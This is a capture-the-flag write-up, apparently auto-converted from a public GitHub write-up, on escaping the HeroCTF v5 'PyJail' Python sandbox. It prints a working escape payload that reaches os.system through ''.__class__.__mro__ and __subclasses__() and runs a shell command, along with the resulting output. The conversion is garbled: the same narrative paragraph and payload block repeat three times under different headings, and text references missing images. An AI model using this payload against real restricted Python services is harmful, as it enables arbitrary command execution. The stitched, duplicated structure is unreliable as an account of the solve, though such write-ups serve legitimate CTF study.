# Pyjail

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E063516DB9DDF694`
> Repository: siunam321/CTF-Writeups
> Original path: HeroCTF-v5/Misc/PyJail/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/Misc/PyJail/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

174 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

174 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Pyjail and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find the flag
- Find the flag (command 2)
- Find the flag (command 3)

## Tools

netcat, python

## Phases

### flag_recovery: Find the flag

In this challenge, we can nc to the instance machine: In here, we can enter some python code: However, some characters are not allow: But we don't know it's a syntax error or a forbidden character... After fumbling around, I found this writeup from CSAW CTF Qualification Round 2020: Payload: What this payload does is using the string '' object to find the os module, and execute OS command via os.system(). Note: You can read more about that in my recent writeup in PwnMe Qualifications : “8 bits”'

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Misc/PyJail)-[2023.05.13|18:17:56(HKT)]
└> nc dyn-03.heroctf.fr 10441
>> hello
An error occured. But which...
>>
```

**Expected:** >> print(''.__class__.__mro__[1].__subclasses__()[109].__init__.__globals__['sys'].modules['os'].__dict__['system']('ls -lah'))
total 16K
drwxr-xr-x 1 root root 4.0K May 12 10:35 .
drwxr-xr-x 1 root root 4.0K May 13 10:17 ..
-rwsr-xr-x 1 root root  133 May 12 10:17 entry.sh
-rwsr-xr-x 1 root root  845 May 12 10:17 pyjail.py
0

### flag_recovery: Find the flag (command 2)

In this challenge, we can nc to the instance machine: In here, we can enter some python code: However, some characters are not allow: But we don't know it's a syntax error or a forbidden character... After fumbling around, I found this writeup from CSAW CTF Qualification Round 2020: Payload: What this payload does is using the string '' object to find the os module, and execute OS command via os.system(). Note: You can read more about that in my recent writeup in PwnMe Qualifications : “8 bits”'

```bash
>> print(1+1)
2
```

**Expected:** >> print(''.__class__.__mro__[1].__subclasses__()[109].__init__.__globals__['sys'].modules['os'].__dict__['system']('ls -lah'))
total 16K
drwxr-xr-x 1 root root 4.0K May 12 10:35 .
drwxr-xr-x 1 root root 4.0K May 13 10:17 ..
-rwsr-xr-x 1 root root  133 May 12 10:17 entry.sh
-rwsr-xr-x 1 root root  845 May 12 10:17 pyjail.py
0

### flag_recovery: Find the flag (command 3)

In this challenge, we can nc to the instance machine: In here, we can enter some python code: However, some characters are not allow: But we don't know it's a syntax error or a forbidden character... After fumbling around, I found this writeup from CSAW CTF Qualification Round 2020: Payload: What this payload does is using the string '' object to find the os module, and execute OS command via os.system(). Note: You can read more about that in my recent writeup in PwnMe Qualifications : “8 bits”'

```bash
>> _
An error occured. But which...
>> a
An error occured. But which...
```

**Expected:** >> print(''.__class__.__mro__[1].__subclasses__()[109].__init__.__globals__['sys'].modules['os'].__dict__['system']('ls -lah'))
total 16K
drwxr-xr-x 1 root root 4.0K May 12 10:35 .
drwxr-xr-x 1 root root 4.0K May 13 10:17 ..
-rwsr-xr-x 1 root root  133 May 12 10:17 entry.sh
-rwsr-xr-x 1 root root  845 May 12 10:17 pyjail.py
0

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HeroCTF-v5/Misc/PyJail/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/Misc/PyJail/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
